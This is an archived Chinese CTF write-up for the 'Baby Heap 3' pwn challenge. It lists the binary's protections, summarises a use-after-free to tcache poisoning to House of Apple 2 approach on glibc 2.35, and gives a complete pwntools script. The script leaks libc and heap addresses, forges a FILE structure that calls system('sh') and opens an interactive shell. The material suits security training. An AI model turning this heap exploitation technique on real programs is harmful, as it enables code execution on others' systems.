---
title: 第九届浙江省大学生网络与信息安全竞赛 初赛 - Baby Heap 3
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2026/11/16/babyheap3.qual
published_at: '2026-11-16'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- House of Apple 2
- glibc2.35
- heap - tcache
- uaf
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:c34c15ad5181e3a7535cf86d8ebccd8d73d511527dcd731cac0ce19ef508cee5
---

> **原文标题**：第九届浙江省大学生网络与信息安全竞赛 初赛 - Baby Heap 3
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2026/11/16/babyheap3.qual>
> **发布日期**：2026-11-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | amd64 |
| RELRO | Full |
| Canary | on |
| NX | on |
| PIE | on |
| strip | no |
| libc | 2.35-0ubuntu3.15 |

## 解题思路

随意 UAF，可以释放后再释放或读写。常规手法泄露信息后打 tcache poisoning
走 House of Apple 2 即可。

## EXPLOIT

```iseeu
from pwn import *
def GOLD_TEXT(x): return f'\x1b[33m{x}\x1b[0m'
EXE = './babyheap3'
context.arch = 'amd64'
ARGS = { 'gdb_args': [
    '-iex', 'set debug-file-directory /libraries/2.35-0ubuntu3.15/.debug',
    '-iex', 'set directories /usr/src/debug/glibc-2.35'],
}

def payload(lo: int):
    global t
    if lo:
        t = process(EXE)
        if lo & 2:
            gdb.attach(t, **ARGS)
    else:
        t = remote('', 9999)
    elf = ELF(EXE)
    libc = elf.libc

    def create(idx: int, size: int):
        t.sendlineafter(b'choice', b'1')
        t.sendlineafter(b'index', str(idx).encode())
        t.sendlineafter(b'size', str(size).encode())

    def revise(idx: int, buf: bytes):
        t.sendlineafter(b'choice', b'2')
        t.sendlineafter(b'index', str(idx).encode())
        t.sendlineafter(b'length', str(len(buf)).encode())
        t.sendafter(b'data', buf)

    def inspect(idx: int) -> bytes:
        t.sendlineafter(b'choice', b'3')
        t.sendlineafter(b'index', str(idx).encode())
        t.recvuntil(b'data: ')
        return t.recvuntil(b'\n1. create', drop=True)

    def discard(idx: int):
        t.sendlineafter(b'choice', b'4')
        t.sendlineafter(b'index', str(idx).encode())

    def leave():
        t.sendlineafter(b'choice', b'5')

    create(0, 0xf8)
    create(1, 0xf8)
    create(2, 0xf8)
    create(15, 0x420)
    create(3, 0xf8)
    discard(15)
    discard(0)

    libc_base = u64(inspect(15)[:8]) - 0x21ace0
    success(GOLD_TEXT(f'Leak libc_base: {libc_base:#x}'))
    libc.address = libc_base

    heap_base = u64(inspect(0)[:8]) << 12
    success(GOLD_TEXT(f'Leak heap_base: {heap_base:#x}'))

    def PROTECT_PTR(val: int, pos: int) -> int:
        return (pos >> 12) ^ val

    discard(1)
    discard(2)
    revise(1, p64(PROTECT_PTR(libc.symbols['_IO_list_all'], heap_base)))
    heap = heap_base + 0x9d0
    revise(3, flat({
        0:      b'  sh;\0',
        0x28:   1,
        0x68:   libc.symbols['system'],
        0x88:   heap - 0x10, # lock
        0xa0:   heap,
        0xd8:   libc.symbols['_IO_wfile_jumps'],
        0xe0:   heap,
        0xe8:   0, # align up 16
    }, filler=b'\0'))

    create(4, 0xf8) # take back chunk 2
    create(5, 0xf8) # take back chunk 1
    create(6, 0xf8) # take back chunk 0 <- _IO_list_all
    revise(6, p64(heap))

    leave()
    t.clean()
    t.interactive()
    t.close()
```
